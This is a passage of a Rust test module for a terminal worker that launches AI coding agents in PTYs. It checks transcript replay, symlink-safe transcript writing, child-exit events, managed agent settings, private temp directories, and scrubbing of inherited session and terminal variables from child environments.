        writer.send_size(size(120)).unwrap();
        writer
            .send(format!("{line}\r\nleft\x1b[100Gright\r\n").into_bytes())
            .unwrap();
        writer.send_size(size(last)).unwrap();
        writer.send(b"after\r\n".to_vec()).unwrap();
        writer.finish();
        let drawn = prior(&recorded_session("exit", root.path(), Some(&other))).unwrap();
        // The pane is narrow when it starts and wide once it is laid out.
        let mut terminal = Terminal::new(TerminalOptions {
            cols: 80,
            rows: 5,
            max_scrollback: 1 << 20,
        })
        .unwrap();
        terminal.vt_write(drawn.as_bytes());
        terminal.resize(120, 30, 1, 1).unwrap();
        let options = ghostty_vt::fmt::FormatterOptions::new()
            .with_format(ghostty_vt::fmt::Format::Plain)
            .with_unwrap(true);
        let shown = ghostty_vt::fmt::Formatter::new(&terminal, options)
            .unwrap()
            .format_vec()
            .unwrap();
        let shown = String::from_utf8(shown).unwrap();
        let shown: Vec<&str> = shown.lines().map(str::trim_end).collect();
        assert!(shown.contains(&line.as_str()), "{last}: {shown:?}");
        let apart = format!("left{}right", " ".repeat(95));
        assert!(shown.contains(&apart.as_str()), "{last}: {shown:?}");
        assert!(shown.contains(&"after"), "{last}: {shown:?}");
    }
}

#[test]
fn only_a_shell_or_command_starts_with_earlier_output() {
    let root = tempdir().unwrap();
    let other = recorded_session("exit", root.path(), None);
    let log = other.transcript_path.as_ref().unwrap();
    crate::secure_file::open_private_append_file(log)
        .unwrap()
        .write_all(b"printed\r\n")
        .unwrap();
    let mut next = recorded_session("exit", root.path(), Some(&other));
    assert!(prior(&next).is_some());
    next.launch.program = "claude".into();
    next.launch.arguments.clear();
    assert_eq!(prior(&next), None);
    // Nor does one that keeps no record, such as a sign-in.
    let mut next = recorded_session("exit", root.path(), Some(&other));
    next.transcript_path = None;
    assert_eq!(prior(&next), None);
}

#[test]
fn transcript_writer_rejects_file_and_directory_symlinks() {
    let root = tempdir().unwrap();
    let directory = root.path().join("transcripts");
    fs::create_dir(&directory).unwrap();
    let victim = directory.join("victim");
    fs::write(&victim, b"unchanged").unwrap();
    let linked_file = directory.join("linked.log");
    symlink(&victim, &linked_file).unwrap();

    assert!(TranscriptWriter::start(linked_file, TerminalId::new(), 1 << 20).is_err());
    assert_eq!(fs::read(&victim).unwrap(), b"unchanged");

    let real_directory = root.path().join("real");
    fs::create_dir(&real_directory).unwrap();
    let linked_directory = root.path().join("linked-directory");
    symlink(&real_directory, &linked_directory).unwrap();
    assert!(
        TranscriptWriter::start(
            linked_directory.join("terminal.log"),
            TerminalId::new(),
            1 << 20
        )
        .is_err()
    );
}

#[test]
fn the_pty_channel_is_bounded() {
    let (pty, _receiver) = crossbeam_channel::bounded(1);
    pty.try_send(PtyMessage::Bytes(vec![1])).unwrap();
    assert!(matches!(
        pty.try_send(PtyMessage::Bytes(vec![2])),
        Err(TrySendError::Full(_))
    ));
}
#[test]
fn hidden_idle_wait_is_driven_by_commands_and_child_exit_channels() {
    let (command_tx, command_rx) = command_channel(1);
    let (_pty_tx, pty_rx) = crossbeam_channel::bounded(1);
    let (child_exit_tx, child_exit_rx) = crossbeam_channel::bounded(1);

    command_tx.send(Command::Hide).unwrap();
    assert!(matches!(
        wait_for_worker_event(
            &command_rx,
            &pty_rx,
            &child_exit_rx,
            &crossbeam_channel::never(),
            false,
            true,
            FOREGROUND_POLL_MIN,
            None,
        ),
        WorkerEvent::Command(Some(Command::Hide))
    ));

    child_exit_tx
        .send(Ok(Some(ExitStatus::with_exit_code(7))))
        .unwrap();
    assert!(matches!(
        wait_for_worker_event(
            &command_rx,
            &pty_rx,
            &child_exit_rx,
            &crossbeam_channel::never(),
            false,
            true,
            FOREGROUND_POLL_MIN,
            None,
        ),
        WorkerEvent::ChildExit(Some(Ok(Some(status)))) if status.exit_code() == 7
    ));
}

#[test]
fn child_exit_is_published_exactly_once() {
    let deliveries = AtomicUsize::new(0);
    let (event_tx, event_rx) = crossbeam_channel::unbounded();
    let mut exited = false;

    for status in [7, 8] {
        if let Some(event) = child_exit_events(
            &mut exited,
            Ok(Some(ExitStatus::with_exit_code(status))),
            false,
        )
        .and_then(|events| events.observed)
        {
            deliveries.fetch_add(1, Ordering::SeqCst);
            event_tx.send(event).unwrap();
        }
    }

    assert_eq!(deliveries.load(Ordering::SeqCst), 1);
    assert!(matches!(
        event_rx.try_recv(),
        Ok(TerminalEvent::Exited {
            exit_code: 7,
            signal: None,
            intentional: false,
        })
    ));
    assert!(event_rx.try_recv().is_err());
}

#[test]
fn close_receipt_suppresses_only_its_requested_kill_not_crashes_or_wait_errors() {
    use std::os::unix::process::ExitStatusExt;

    let killed = || ExitStatus::from(std::process::ExitStatus::from_raw(libc::SIGKILL));
    assert!(matches!(
        child_exit_events(&mut false, Ok(Some(killed())), true).and_then(|events| events.observed),
        Some(TerminalEvent::Exited {
            intentional: true,
            signal: Some(_),
            ..
        })
    ));
    assert!(matches!(
        child_exit_events(&mut false, Ok(Some(killed())), false).and_then(|events| events.observed),
        Some(TerminalEvent::Exited {
            intentional: false,
            ..
        })
    ));
    let crashed = ExitStatus::from(std::process::ExitStatus::from_raw(libc::SIGSEGV));
    assert!(matches!(
        child_exit_events(&mut false, Ok(Some(crashed)), true).and_then(|events| events.observed),
        Some(TerminalEvent::Exited {
            intentional: false,
            ..
        })
    ));
    assert!(matches!(
        child_exit_events(&mut false, Ok(Some(ExitStatus::with_exit_code(7))), true)
            .and_then(|events| events.observed),
        Some(TerminalEvent::Exited {
            exit_code: 7,
            intentional: false,
            ..
        })
    ));
    assert!(matches!(
        child_exit_events(&mut false, Err("reaper failed".into()), true)
            .and_then(|events| events.observed),
        Some(TerminalEvent::Error {
            operation: "wait for child",
            ..
        })
    ));
}

fn env_recipe(environment: BTreeMap<String, String>) -> LaunchRecipe {
    LaunchRecipe {
        unset_environment: Default::default(),
        program: "/bin/sh".to_owned(),
        arguments: Vec::new(),
        working_directory: PathBuf::from("/"),
        environment,
    }
}

#[test]
fn managed_claude_terminal_reports_preserve_existing_settings() {
    const FIXTURE: &str = "CAGENTS_MANAGED_CLAUDE_REPORT_FIXTURE";
    let Some(fixture) = std::env::var_os(FIXTURE).map(PathBuf::from) else {
        let parent = std::env::temp_dir().canonicalize().unwrap();
        let directory = tempfile::tempdir_in(parent).unwrap();
        let output = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "terminal::worker::tests::managed_claude_terminal_reports_preserve_existing_settings",
                "--nocapture",
            ])
            .env_clear()
            .env("PATH", "/usr/bin:/bin")
            .env("HOME", directory.path())
            .env("XDG_DATA_HOME", directory.path().join("data"))
            .env("XDG_CONFIG_HOME", directory.path().join("config"))
            .env("XDG_RUNTIME_DIR", directory.path())
            .env(FIXTURE, directory.path())
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "{}\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
        );
        return;
    };

    let homes = crate::account::home::Homes::installation().unwrap();
    let store = crate::account::registry::Store::installation().unwrap();
    let provider = crate::agent::Provider::Claude;
    let (_, account) = store
        .create_pending(&homes, provider, 1, || homes.create(provider, None))
        .unwrap();
    let foreign = fixture.join("linked-home");
    fs::create_dir(&foreign).unwrap();
    let original = r#"{"theme":"dark","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"user-hook"}]}]}}"#;
    let saved = r#"{"theme":"light","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"saved-hook"}]}]}}"#;
    let explicit =
        r#"{"hooks":{"SessionEnd":[{"hooks":[{"type":"command","command":"explicit-hook"}]}]}}"#;
    fs::write(fixture.join("explicit.json"), explicit).unwrap();
    let program = fixture.join("claude");
    fs::write(
        &program,
        r#"#!/bin/sh
set -eu
cp "$CLAUDE_CONFIG_DIR/settings.json" settings-at-start
mv settings-save "$CLAUDE_CONFIG_DIR/settings.json"
printf '%s\n' "$CLAUDE_CODE_PLUGIN_DIRS" "$@" > received.part
mv received.part received
"#,
    )
    .unwrap();
    fs::set_permissions(&program, fs::Permissions::from_mode(0o700)).unwrap();

    let settings_args = ["--settings", "explicit.json", "--setting-sources=project"];
    let provisioned = fs::read_to_string(account.join("settings.json")).unwrap();
    for (home, through_shell, original) in [
        (&account, false, original),
        (&account, true, original),
        (&account, false, provisioned.as_str()),
        (&foreign, false, original),
    ] {
        let settings = home.join("settings.json");
        fs::write(&settings, original).unwrap();
        fs::write(fixture.join("settings-save"), saved).unwrap();
        let mut recipe = env_recipe(BTreeMap::from([
            ("CLAUDE_CONFIG_DIR".into(), home.to_str().unwrap().into()),
            ("CLAUDE_CODE_PLUGIN_DIRS".into(), "~/user-plugin".into()),
        ]));
        recipe.working_directory = fixture.clone();
        if !through_shell {
            recipe.program = program.to_str().unwrap().into();
            recipe.arguments = settings_args.map(str::to_owned).to_vec();
        }
        let (worker, _) = capture_worker_with(recipe, TerminalConfig::default());
        if through_shell {
            std::io::Write::write_all(
                &mut File::from(worker.master.duplicate().unwrap()),
                b"exec ./claude --settings explicit.json --setting-sources=project\n",
            )
            .unwrap();
        }
        let received = fixture.join("received");
        crate::test_timing::eventually("the Claude fixture's launch settings", || {
            received.is_file()
        });
        worker.run();
        assert_eq!(
            fs::read_to_string(fixture.join("settings-at-start")).unwrap(),
            original
        );
        assert_eq!(fs::read_to_string(settings).unwrap(), saved);
        assert_eq!(
            fs::read_to_string(fixture.join("explicit.json")).unwrap(),
            explicit
        );
        let output = fs::read_to_string(&received).unwrap();
        fs::remove_file(received).unwrap();
        let mut lines = output.lines();
        let plugins = std::env::split_paths(lines.next().unwrap()).collect::<Vec<_>>();
        assert!(lines.eq(settings_args));
        assert_eq!(
            plugins.first().unwrap(),
            std::path::Path::new("~/user-plugin")
        );
        if home == &account {
            assert_eq!(plugins.len(), 2, "the managed launch needs a report plugin");
            let hooks = fs::read_to_string(plugins[1].join("hooks/hooks.json")).unwrap();
            let hooks: serde_json::Value = serde_json::from_str(&hooks).unwrap();
            for event in ["SessionStart", "SessionEnd"] {
                assert!(
                    hooks["hooks"][event][0]["hooks"][0]["command"]
                        .as_str()
                        .unwrap()
                        .contains("--terminal-conversation-report claude")
                );
            }
        } else {
            assert_eq!(plugins.len(), 1);
        }
    }
}

#[test]
fn a_claude_terminal_asks_for_the_subagent_cache_default_unless_settings_decide() {
    let directory = crate::test_fixture::tempdir().unwrap();
    let settings = directory.path().join("settings.json");
    let reported = directory.path().join("reported-lifetime");
    // Both variables: the lifetime, and the mark that cagents chose it.
    let hour = "1h 1h";
    let neither = "unset unset";
    for (program, chosen, expected) in [
        ("claude", None, hour),
        (
            "claude",
            Some(r#"{"subagentPromptCacheTtl":"5m"}"#),
            neither,
        ),
        ("claude", Some(r#"{"subagentPromptCacheTtl":"1h"}"#), hour),
        ("shell", None, neither),
    ] {
        match chosen {
            Some(chosen) => fs::write(&settings, chosen).unwrap(),
            None => _ = fs::remove_file(&settings),
        }
        let entrypoint = directory.path().join(program);
        fs::write(
            &entrypoint,
            "#!/bin/sh\n\
             printf '%s %s' \"${CLAUDE_CODE_SUBAGENT_PROMPT_CACHE_TTL-unset}\" \
             \"${CAGENTS_SUBAGENT_CACHE_DEFAULT-unset}\" > lifetime.part\n\
             /bin/mv lifetime.part reported-lifetime\n",
        )
        .unwrap();
        fs::set_permissions(&entrypoint, fs::Permissions::from_mode(0o700)).unwrap();
        let home = directory.path().to_str().unwrap();
        let mut recipe = env_recipe(BTreeMap::from([
            ("HOME".into(), home.into()),
            ("CLAUDE_CONFIG_DIR".into(), home.into()),
        ]));
        recipe.program = entrypoint.to_str().unwrap().into();
        recipe.working_directory = directory.path().into();
        let config = TerminalConfig {
            execution_environment: Some(crate::terminal_ipc::ChatExecutionEnvironment(
                recipe.environment.clone(),
            )),
            ..TerminalConfig::default()
        };
        let (worker, _) = capture_worker_with(recipe, config);
        crate::test_timing::eventually("the terminal's cache lifetime", || reported.is_file());
        worker.run();
        assert_eq!(
            fs::read_to_string(&reported).unwrap(),
            expected,
            "{program} {chosen:?}"
        );
        fs::remove_file(&reported).unwrap();
    }
}

#[test]
fn codex_terminal_uses_private_temp_variables_and_cleans_up_on_exit() {
    use std::path::Path;

    #[cfg(target_os = "linux")]
    if crate::daemon::codex_temp::cleanup_fixture::run() {
        return;
    }

    let directory = tempdir().unwrap();
    let shared = directory.path().join("shared");
    let runtime = directory.path().join("runtime");
    fs::create_dir(&shared).unwrap();
    fs::create_dir(&runtime).unwrap();
    let physical_shared = shared.canonicalize().unwrap();
    let reported = directory.path().join("reported-tmpdir");
    let mut previous_tmpdir = None;

    for (program, returned) in [("codex", false), ("codex", true), ("shell", false)] {
        let entrypoint = directory.path().join(program);
        fs::write(
            &entrypoint,
            "#!/bin/sh\n\
             printf '%s\\n' \"$TMPDIR\" \"$TMP\" \"$TEMP\" > tmpdir.part\n\
             /bin/mv tmpdir.part reported-tmpdir\n\
             read -r line\n",
        )
        .unwrap();
        fs::set_permissions(&entrypoint, fs::Permissions::from_mode(0o700)).unwrap();
        let mut recipe = env_recipe(BTreeMap::from([
            ("HOME".into(), directory.path().to_str().unwrap().into()),
            ("TMPDIR".into(), "shared".into()),
            ("TMP".into(), "original-tmp".into()),
            ("TEMP".into(), "original-temp".into()),
            ("XDG_RUNTIME_DIR".into(), runtime.to_str().unwrap().into()),
        ]));
        recipe.program = entrypoint.to_str().unwrap().into();
        recipe.working_directory = directory.path().into();
        let config = TerminalConfig {
            execution_environment: returned
                .then(|| crate::terminal_ipc::ChatExecutionEnvironment(recipe.environment.clone())),
            ..TerminalConfig::default()
        };
        if returned {
            recipe
                .environment
                .insert("TMPDIR".into(), runtime.to_str().unwrap().into());
        }
        let (worker, _) = capture_worker_with(recipe, config);
        #[cfg(target_os = "linux")]
        if program == "codex" {
            crate::daemon::codex_temp::cleanup_fixture::include_provider(worker.child.pid());
        }
        crate::test_timing::eventually("the terminal's TMPDIR report", || reported.is_file());
        let values = fs::read_to_string(&reported).unwrap();
        let [tmpdir, tmp, temp]: [&str; 3] = values.lines().collect::<Vec<_>>().try_into().unwrap();
        let tmpdir = PathBuf::from(tmpdir);
        fs::remove_file(&reported).unwrap();

        if program == "codex" {
            assert_eq!(tmpdir.parent(), Some(physical_shared.as_path()));
            assert_eq!(Path::new(tmp), tmpdir);
            assert_eq!(Path::new(temp), tmpdir);
            assert_ne!(Some(&tmpdir), previous_tmpdir.as_ref());
            assert_eq!(
                fs::metadata(&tmpdir).unwrap().permissions().mode() & 0o777,
                0o700
            );
            fs::create_dir(tmpdir.join(".git")).unwrap();
        } else {
            assert_eq!(tmpdir, Path::new("shared"));
            assert_eq!(tmp, "original-tmp");
            assert_eq!(temp, "original-temp");
        }

        std::io::Write::write_all(
            &mut File::from(worker.master.duplicate().unwrap()),
            b"done\n",
        )
        .unwrap();
        worker.run();
        if program == "codex" {
            #[cfg(target_os = "linux")]
            assert!(!tmpdir.exists());
            #[cfg(target_os = "macos")]
            assert!(
                tmpdir.is_dir(),
                "Darwin cannot prove that no detached process uses TMPDIR"
            );
            previous_tmpdir = Some(tmpdir);
        }
        assert!(shared.is_dir());
        assert!(!shared.join(".git").exists());
    }
}

#[cfg(target_os = "linux")] // Beneath a private subreaper, which only Linux has.
#[test]
fn a_detached_codex_terminal_child_can_use_tmpdir_after_the_terminal_exits() {
    use std::path::Path;

    if crate::retained_fixture::run_isolated() {
        return;
    }
    let directory = tempdir().unwrap();
    let release = directory.path().join("release");
    assert!(
        std::process::Command::new("/usr/bin/mkfifo")
            .arg(&release)
            .status()
            .unwrap()
            .success()
    );
    // Keep both ends open so the detached child can start without blocking
    // on opening its end and waits here until the terminal has exited.
    let mut release = fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open(release)
        .unwrap();
    let program = directory.path().join("codex");
    fs::write(
        &program,
        r#"#!/bin/sh
/usr/bin/setsid /bin/sh -c '
    printf "%s\n%s" "$$" "$TMPDIR" > reported.part
    /bin/mv reported.part reported
    read -r line
    printf "detached" > "$TMPDIR/used-after-exit"
' < release > /dev/null 2>&1 &
read -r line
"#,
    )
    .unwrap();
    fs::set_permissions(&program, fs::Permissions::from_mode(0o700)).unwrap();
    let launch = LaunchRecipe {
        program: program.to_str().unwrap().into(),
        working_directory: directory.path().into(),
        ..env_recipe(BTreeMap::from([
            ("HOME".into(), directory.path().to_str().unwrap().into()),
            ("TMPDIR".into(), directory.path().to_str().unwrap().into()),
        ]))
    };
    let session = TerminalSession {
        launch: launch.clone(),
        continuity: crate::model::TerminalContinuity::RelaunchAvailable {
            recipe: launch,
            last_exit: None,
        },
        ..shell_session("")
    };
    let terminal = TerminalHandle::spawn(session, TerminalConfig::default(), |_| {}).unwrap();
    let report = directory.path().join("reported");
    crate::test_timing::eventually("the detached child's TMPDIR report", || report.is_file());
    let report = fs::read_to_string(report).unwrap();
    let (pid, tmpdir) = report.split_once('\n').unwrap();
    let pid = pid.parse::<i32>().unwrap();
    let tmpdir = Path::new(tmpdir);
    let base = directory.path().canonicalize().unwrap();
    assert_eq!(tmpdir.parent(), Some(base.as_path()));
    terminal.input(b"done\n").unwrap();
    crate::test_timing::eventually("the terminal's natural exit", || terminal.is_completed());
    assert!(tmpdir.is_dir());
    let marker = tmpdir.join("used-after-exit");
    std::io::Write::write_all(&mut release, b"done\n").unwrap();
    crate::test_timing::eventually("the detached child using its TMPDIR", || {
        fs::read(&marker).is_ok_and(|bytes| bytes == b"detached")
    });
    let environment = format!("/proc/{pid}/environ");
    crate::test_timing::eventually("the detached child's exit", || {
        fs::read(&environment).is_ok_and(|bytes| bytes.is_empty())
            || !Path::new(&environment).exists()
    });
}

#[test]
fn a_recipe_saved_inside_another_session_does_not_hand_the_child_its_socket() {
    let command = command_from_recipe(&env_recipe(BTreeMap::from([
        ("CLAUDECODE".to_owned(), "1".to_owned()),
        (
            "CLAUDE_CODE_MESSAGING_SOCKET".to_owned(),
            "/run/parent.sock".to_owned(),
        ),
        ("CLAUDE_CODE_SESSION_ID".to_owned(), "parent".to_owned()),
        ("CLAUDE_CONFIG_DIR".to_owned(), "/home/a/.claude".to_owned()),
    ])));
    for name in [
        "CLAUDECODE",
        "CLAUDE_CODE_MESSAGING_SOCKET",
        "CLAUDE_CODE_SESSION_ID",
    ] {
        assert_eq!(command.get_env(name), None, "{name} reached the child");
    }
    assert_eq!(
        command.get_env("CLAUDE_CONFIG_DIR"),
        Some(OsStr::new("/home/a/.claude"))
    );
}

#[test]
fn a_returned_conversation_does_not_hand_the_child_a_parent_session() {
    let mut recipe = env_recipe(BTreeMap::new());
    recipe.unset_environment = ["ANTHROPIC_API_KEY".to_owned()].into();
    let command = command_from_execution(
        &recipe,
        &crate::terminal_ipc::ChatExecutionEnvironment(BTreeMap::from([
            ("CLAUDECODE".to_owned(), "1".to_owned()),
            (
                "CLAUDE_CODE_MESSAGING_SOCKET".to_owned(),
                "/run/parent.sock".to_owned(),
            ),
            ("ANTHROPIC_API_KEY".to_owned(), "removed".to_owned()),
            ("CLAUDE_CONFIG_DIR".to_owned(), "/home/a/.claude".to_owned()),
        ])),
    );
    for name in [
        "CLAUDECODE",
        "CLAUDE_CODE_MESSAGING_SOCKET",
        "ANTHROPIC_API_KEY",
    ] {
        assert_eq!(command.get_env(name), None, "{name} reached the child");
    }
    assert_eq!(
        command.get_env("CLAUDE_CONFIG_DIR"),
        Some(OsStr::new("/home/a/.claude"))
    );
}

#[test]
fn child_environment_advertises_our_own_terminal_identity() {
    let command = command_from_recipe(&env_recipe(BTreeMap::new()));

    assert_eq!(command.get_env("TERM"), Some(OsStr::new("xterm-256color")));
    assert_eq!(command.get_env("COLORTERM"), Some(OsStr::new("truecolor")));
    assert_eq!(command.get_env("TERM_PROGRAM"), Some(OsStr::new("cagents")));
    assert_eq!(
        command.get_env("TERM_PROGRAM_VERSION"),
        Some(OsStr::new(crate::version()))
    );
    // The test below proves the scrub removes names; this one proves
    // `command_from_recipe` still calls it. Only markers this host
    // actually set can witness that, so the assertion is conditional
    // rather than absent: on a host inside kitty or tmux it is real
    // coverage of the call site, and on a bare host it costs nothing.
    for name in INHERITED_TERMINAL_MARKERS {
        if matches!(*name, "TERM_PROGRAM" | "TERM_PROGRAM_VERSION" | "COLORTERM") {
            // Set again, deliberately, after the scrub.
            continue;
        }
        if std::env::var_os(name).is_some() {
            assert_eq!(command.get_env(name), None, "{name} reached the child");
        }
    }
}

#[test]
fn every_inherited_marker_is_dropped_from_the_child_environment() {
    // Planted rather than inherited: `CommandBuilder::new` seeds its map
    // from `std::env::vars_os`, so asserting absence on a fresh command
    // would pass on any host that never set these - which is every host
    // for most of the list, and so would pass with the scrub deleted.
    let mut command = CommandBuilder::new("/bin/sh");
    command.env_clear();
    for name in INHERITED_TERMINAL_MARKERS {
        command.env(name, "planted");
    }
    let sessions = [
        "CLAUDECODE",
        "CLAUDE_CODE_MESSAGING_SOCKET",
        "CODEX_ESCALATE_SOCKET",
    ];
    for name in sessions {
        command.env(name, "planted");
    }
    command.env(holder::CUSTODY_MARKER_ENV, "planted");
    command.env(crate::install::REPLACED_CURRENT_ENV, "0.2.21");
    command.env("CLAUDE_CONFIG_DIR", "/home/a/.claude");

    scrub_inherited_markers(&mut command);

    for name in INHERITED_TERMINAL_MARKERS.iter().chain(&sessions) {
        assert_eq!(command.get_env(name), None, "{name} survived the scrub");
    }
    assert_eq!(
        command.get_env(holder::CUSTODY_MARKER_ENV),
        None,
        "{} survived the scrub",
        holder::CUSTODY_MARKER_ENV
    );
    assert_eq!(
        command.get_env(crate::install::REPLACED_CURRENT_ENV),
        None,
        "{} survived the scrub",
        crate::install::REPLACED_CURRENT_ENV
    );
    assert_eq!(
        command.get_env("CLAUDE_CONFIG_DIR"),
        Some(OsStr::new("/home/a/.claude"))
    );
    // Each control channel named as well, so that shortening the list is a
    // test failure and not merely a smaller loop: these reach the user's
    // real kitty instance, multiplexer session, Konsole and editor.
    for channel in [
        "KITTY_LISTEN_ON",
        "TMUX",
        "TMUX_PANE",
        "STY",
        "ZELLIJ",
        "ZELLIJ_SESSION_NAME",
        "ZELLIJ_PANE_ID",
        "KONSOLE_DBUS_SERVICE",
        "KONSOLE_DBUS_SESSION",
        "NVIM",
        "NVIM_LISTEN_ADDRESS",
        "VSCODE_IPC_HOOK_CLI",
        "EMACS_SERVER_FILE",
    ] {
        assert!(
            INHERITED_TERMINAL_MARKERS.contains(&channel),
            "{channel} is not scrubbed"
        );
    }
}

#[test]
fn inherited_color_policy_does_not_disable_or_misidentify_the_pty() {
    let mut command = CommandBuilder::new("/bin/sh");
    command.env_clear();
    for (name, value) in [
        ("NO_COLOR", "1"),
        ("FORCE_COLOR", "0"),
        ("CLICOLOR", "0"),
        ("CLICOLOR_FORCE", "1"),
        ("COLORFGBG", "0;15"),
    ] {
        command.env(name, value);
    }
    scrub_inherited_markers(&mut command);
    for name in [
        "NO_COLOR",
        "FORCE_COLOR",
        "CLICOLOR",
        "CLICOLOR_FORCE",
        "COLORFGBG",
    ] {
        assert_eq!(command.get_env(name), None, "{name} reached the PTY");
    }
}

#[test]
fn explicit_recipe_environment_overrides_terminal_defaults() {
    let command = command_from_recipe(&env_recipe(BTreeMap::from([
        ("TERM".to_owned(), "dumb".to_owned()),
        ("KITTY_WINDOW_ID".to_owned(), "3".to_owned()),
        ("NO_COLOR".to_owned(), "1".to_owned()),
        ("FORCE_COLOR".to_owned(), "0".to_owned()),
        ("CLICOLOR".to_owned(), "0".to_owned()),
        ("CLICOLOR_FORCE".to_owned(), "1".to_owned()),
        ("COLORFGBG".to_owned(), "0;15".to_owned()),
        ("COLORTERM".to_owned(), "24bit".to_owned()),
    ])));

    assert_eq!(command.get_env("TERM"), Some(OsStr::new("dumb")));
    assert_eq!(command.get_env("KITTY_WINDOW_ID"), Some(OsStr::new("3")));
    assert_eq!(command.get_env("COLORTERM"), Some(OsStr::new("24bit")));
    assert_eq!(command.get_env("NO_COLOR"), Some(OsStr::new("1")));
    assert_eq!(command.get_env("FORCE_COLOR"), Some(OsStr::new("0")));
    assert_eq!(command.get_env("CLICOLOR"), Some(OsStr::new("0")));
    assert_eq!(command.get_env("CLICOLOR_FORCE"), Some(OsStr::new("1")));
    assert_eq!(command.get_env("COLORFGBG"), Some(OsStr::new("0;15")));
}

#[test]
fn every_terminal_keeps_antigravity_s_sign_in_where_its_agents_read_it() {
    let name = crate::agent::antigravity::FILE_TOKEN_STORAGE;
    let on = OsStr::new(crate::agent::antigravity::FILE_TOKEN_STORAGE_ON);
    // A shell the reader starts, and a recipe saved with another value or
    // asking for it to be removed, all start with it set.
    let shell = command_from_recipe(&env_recipe(BTreeMap::new()));
    assert_eq!(shell.get_env(name), Some(on));
    let saved = command_from_recipe(&env_recipe(BTreeMap::from([(
        name.to_owned(),
        "0".to_owned(),
    )])));
    assert_eq!(saved.get_env(name), Some(on));
    let mut removing = env_recipe(BTreeMap::new());
    removing.unset_environment.insert(name.to_owned());
    assert_eq!(command_from_recipe(&removing).get_env(name), Some(on));
    // So does a conversation returned to its terminal with the exact
    // environment it ran with, even one from before cagents set it.
    let returned = command_from_execution(
        &removing,
        &crate::terminal_ipc::ChatExecutionEnvironment(BTreeMap::from([(
            name.to_owned(),
            "0".to_owned(),
        )])),
    );
    assert_eq!(returned.get_env(name), Some(on));
}

#[test]
fn removed_managed_home_cannot_relaunch_from_final_pty_environment() {
    const CHILD: &str = "CAGENTS_REMOVED_ACCOUNT_PTY_TEST";
    if std::env::var_os(CHILD).is_none() {
        let parent = std::env::temp_dir().canonicalize().unwrap();
        let directory = tempfile::tempdir_in(parent).unwrap();
        let data = directory.path().join("data");
        #[cfg(target_os = "linux")]
        let managed_data = data.join(crate::instance::storage_name());
        #[cfg(target_os = "macos")]
        let managed_data = {
            // ProjectDirs uses the child's HOME instead of XDG_DATA_HOME
            // on Darwin. Carry the real installation's relative layout.
            let base = directories::BaseDirs::new().unwrap();
            let project = crate::instance::project_dirs().unwrap();
            directory
                .path()
                .join(project.data_dir().strip_prefix(base.home_dir()).unwrap())
        };
        let managed = managed_data.join("accounts/codex/12345678-1234-4234-8234-123456789abc");
        for mode in ["inherited", "returned"] {
            assert!(std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", "terminal::worker::tests::removed_managed_home_cannot_relaunch_from_final_pty_environment", "--nocapture"])
                .env_clear().env(CHILD, mode).env("HOME", directory.path())
                // The child names its storage as this process does.
                .envs(std::env::var_os(crate::instance::DEVELOPMENT_INSTANCE_ENV)
                    .map(|instance| (crate::instance::DEVELOPMENT_INSTANCE_ENV, instance)))
                .env("XDG_DATA_HOME", &data)
                .env("PATH", "/usr/bin:/bin")
                .env("CODEX_HOME", &managed)
                .status().unwrap().success());
        }
        return;
    }
    let homes = crate::account::home::Homes::installation().unwrap();
    let home = homes.path(
        crate::agent::Provider::Codex,
        uuid::Uuid::parse_str("12345678-1234-4234-8234-123456789abc").unwrap(),
    );
    // The child would recreate this absent home if authorization accidentally
    // inspected only the durable recipe rather than the actual launch.
    let mut recipe = env_recipe(BTreeMap::new());
    recipe.arguments = vec!["-c".into(), "mkdir -p \"$CODEX_HOME\"".into()];
    let returned = std::env::var(CHILD).unwrap() == "returned";
    let config = TerminalConfig {
        execution_environment: returned.then(|| {
            crate::terminal_ipc::ChatExecutionEnvironment(BTreeMap::from([(
                "CODEX_HOME".into(),
                home.to_str().unwrap().into(),
            )]))
        }),
        ..TerminalConfig::default()
    };
    let session = TerminalSession {
        owned_codex_listener: None,
        recovery_origin: None,
        predecessor: None,
        id: crate::model::TerminalId::new(),
        launch: recipe.clone(),
        transcript_path: None,
        resume_hint: None,
        continuity: crate::model::TerminalContinuity::RelaunchAvailable {
            recipe,
            last_exit: None,
        },
    };
    let (_tx, commands) = command_channel(1);
    let (events, _receiver) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(true, Arc::new(|_| {})));
    let failure = Worker::start(session, config, None, commands, events, published)
        .err()
        .expect("removed account blocks PTY creation");
    assert!(failure.contains("removed"), "{failure}");
    assert!(
        !home.exists(),
        "the CLI must never recreate the removed home"
    );
}

#[test]
fn selected_account_removals_win_in_fresh_and_returned_pty_children() {
    let directory = tempfile::tempdir().unwrap();
    for returned in [false, true] {
        let mut recipe = env_recipe(BTreeMap::from([
            ("CODEX_API_KEY".into(), "fixture-key".into()),
            ("CODEX_HOME".into(), "/selected".into()),
        ]));
        recipe.working_directory = directory.path().into();
        recipe.unset_environment.insert("CODEX_API_KEY".into());
        recipe.arguments = vec![
            "-c".into(),
            "[ -z \"${CODEX_API_KEY+x}\" ] && [ \"$CODEX_HOME\" = /selected ] && : > isolated"
                .into(),
        ];
        let config = TerminalConfig {
            execution_environment: returned
                .then(|| crate::terminal_ipc::ChatExecutionEnvironment(recipe.environment.clone())),
            ..TerminalConfig::default()
        };
        let (worker, _) = capture_worker_with(recipe, config);
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while !directory.path().join("isolated").exists() {
            assert!(
                std::time::Instant::now() < deadline,
                "PTY did not enforce selected account environment"
            );
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        worker.run();
        std::fs::remove_file(directory.path().join("isolated")).unwrap();
    }
}

/// A shell in a development instance runs `cagents` against that
/// instance's daemon, whatever environment it was handed; outside one it
/// never inherits a stale instance.
#[cfg_attr(
    not(any(debug_assertions, feature = "development")),
    ignore = "development instances exist only in development builds"
)]
#[test]
fn terminals_keep_their_development_instance_and_only_theirs() {
    const CHILD: &str = "CAGENTS_TERMINAL_INSTANCE_TEST";
    const NAME: &str = "probe";
    let test = "terminal::worker::tests::terminals_keep_their_development_instance_and_only_theirs";
    let Some(expected) = std::env::var_os(CHILD) else {
        let directory = tempfile::tempdir().unwrap();
        for instance in [Some(NAME), None] {
